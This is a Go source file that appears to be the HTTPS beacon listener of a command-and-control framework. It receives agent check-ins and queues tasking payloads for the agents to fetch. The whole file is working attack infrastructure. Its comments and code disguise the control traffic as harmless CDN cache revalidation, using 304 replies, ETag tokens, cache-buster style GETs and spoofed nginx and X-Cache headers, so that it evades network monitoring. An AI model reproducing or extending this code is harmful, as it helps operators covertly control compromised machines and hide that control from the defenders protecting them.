package httpsbeacon

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"sync"
	"time"

	"rangoon/internal/protocol"
	"rangoon/internal/server"
	"rangoon/internal/transport"
)

type Listener struct {
	cfg     transport.Config
	done    chan struct{}
	pending pendingStore

	mu  sync.Mutex
	err error
}

func New(cfg transport.Config) *Listener {
	return &Listener{
		cfg:     cfg,
		done:    make(chan struct{}),
		pending: newPendingStore(),
	}
}

// idleCtMax is the ciphertext length of an empty Inner{type:"ok"} reply;
// anything at or below it carries no tasks/streams.
const idleCtMax = 64

const pendingTTL = 2 * time.Minute

// isIdleReply reports whether the encrypted reply carries no payload.
func isIdleReply(env *protocol.Envelope) bool {
	return env.Type == "msg" && len(env.Ct) <= idleCtMax
}

type pendingItem struct {
	env      *protocol.Envelope
	wasCover bool
	expires  time.Time
}

// pendingStore holds tasking payloads until the agent fetches them via
// GET - the malleable GET/POST split: POST exchanges carry results and
// return cache metadata (304 when idle, an ETag token when tasking is
// pending), GET revalidates and fetches the payload.
type pendingStore struct {
	mu    sync.Mutex
	items map[string]pendingItem
}

func newPendingStore() pendingStore {
	return pendingStore{items: make(map[string]pendingItem)}
}

func (p *pendingStore) put(env *protocol.Envelope, wasCover bool) string {
	raw := make([]byte, 16)
	_, _ = rand.Read(raw)
	token := hex.EncodeToString(raw)

	p.mu.Lock()
	defer p.mu.Unlock()
	now := time.Now()
	for k, v := range p.items {
		if now.After(v.expires) {
			delete(p.items, k)
		}
	}
	p.items[token] = pendingItem{env: env, wasCover: wasCover, expires: now.Add(pendingTTL)}
	return token
}

func (p *pendingStore) take(token string) (pendingItem, bool) {
	if token == "" {
		return pendingItem{}, false
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	item, ok := p.items[token]
	if ok {
		delete(p.items, token)
	}
	return item, ok
}

func (l *Listener) Type() string { return transport.NormalizeType(l.cfg.Type) }

func (l *Listener) Done() <-chan struct{} { return l.done }

func (l *Listener) Err() error {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.err
}

func (l *Listener) setErr(err error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.err = err
}

func (l *Listener) Start(ctx context.Context, ready chan<- error) {
	defer close(l.done)

	if l.cfg.Envelope == nil {
		err := fmt.Errorf("%s transport requires an envelope handler", l.Type())
		l.setErr(err)
		ready <- err
		return
	}
	cert, err := server.LoadOrCreateCertWithHosts(l.cfg.StateDir, l.cfg.TLSHosts, l.cfg.RotateTLS)
	if err != nil {
		l.setErr(err)
		ready <- err
		return
	}
	transportPath := l.cfg.Path
	if transportPath == "" {
		transportPath = transport.DefaultPath(l.Type())
	}

	mux := http.NewServeMux()
	for _, path := range transport.PathsWithLegacy(l.Type(), transportPath) {
		mux.HandleFunc("POST "+path, l.handleBeacon)
		mux.HandleFunc("GET "+path, l.handleFetch)
	}
	mux.HandleFunc("GET /health", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintln(w, "ok")
	})

	httpSrv := &http.Server{
		Addr:    l.cfg.BindAddr,
		Handler: mux,
		TLSConfig: &tls.Config{
			Certificates: []tls.Certificate{cert},
			MinVersion:   tls.VersionTLS13,
			ClientAuth:   l.cfg.ClientAuth,
			ClientCAs:    l.cfg.ClientCAs,
		},
	}
	go func() {
		<-ctx.Done()
		shutdownCtx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		if err := httpSrv.Shutdown(shutdownCtx); err != nil {
			_ = httpSrv.Close()
		}
	}()

	ln, err := tls.Listen("tcp", l.cfg.BindAddr, httpSrv.TLSConfig)
	if err != nil {
		l.setErr(err)
		ready <- err
		return
	}
	ready <- nil

	err = httpSrv.Serve(ln)
	if err != nil && !errors.Is(err, http.ErrServerClosed) {
		l.setErr(err)
	}
}

func (l *Listener) handleBeacon(w http.ResponseWriter, r *http.Request) {
	if err := transport.ValidateAgentQuery(r.URL.Query()); err != nil {
		http.Error(w, err.Error(), http.StatusUpgradeRequired)
		return
	}
	body, err := io.ReadAll(r.Body)
	if err != nil {
		http.Error(w, "bad request", http.StatusBadRequest)
		return
	}
	env, wasCover, err := protocol.UnwrapEnvelope(body)
	if err != nil {
		http.Error(w, "bad request", http.StatusBadRequest)
		return
	}
	resp := l.cfg.Envelope(env)
	if resp == nil {
		resp = &protocol.Envelope{Type: "error", Err: "internal"}
	}

	// GET/POST split applies to cover-speaking agents only; raw/legacy
	// envelopes keep the direct response for compatibility.
	if wasCover {
		if isIdleReply(resp) {
			// nothing to say: a tiny, boring cache revalidation
			w.WriteHeader(http.StatusNotModified)
			return
		}
		if resp.Ct != nil {
			// tasking pending: hand back a cache token, payload comes
			// via GET (looks like a cache-buster fetch)
			token := l.pending.put(resp, wasCover)
			w.Header().Set("ETag", `"`+token+`"`)
			w.Header().Set("Cache-Control", "no-cache")
			w.WriteHeader(http.StatusOK)
			return
		}
	}

	w.Header().Set("Content-Type", "application/json")
	if wasCover {
		// answer in kind, dressed as a CDN cache-control response
		w.Header().Set("Server", "nginx")
		w.Header().Set("X-Cache", "HIT")
		wrapped, werr := protocol.WrapEnvelope(resp)
		if werr == nil {
			_, _ = w.Write(wrapped)
			return
		}
	}
	_ = json.NewEncoder(w).Encode(resp)
}

// handleFetch serves pending tasking payloads for the GET half of the
// split (agent GETs <path>?v=<token> like a cache-busting asset fetch).
func (l *Listener) handleFetch(w http.ResponseWriter, r *http.Request) {
	if err := transport.ValidateAgentQuery(r.URL.Query()); err != nil {
		http.Error(w, err.Error(), http.StatusUpgradeRequired)
		return
	}
	item, ok := l.pending.take(r.URL.Query().Get("v"))
	if !ok {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}

	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Server", "nginx")
	w.Header().Set("X-Cache", "HIT")
	if item.wasCover {
		if wrapped, err := protocol.WrapEnvelope(item.env); err == nil {
			_, _ = w.Write(wrapped)
			return
		}
	}
	_ = json.NewEncoder(w).Encode(item.env)
}
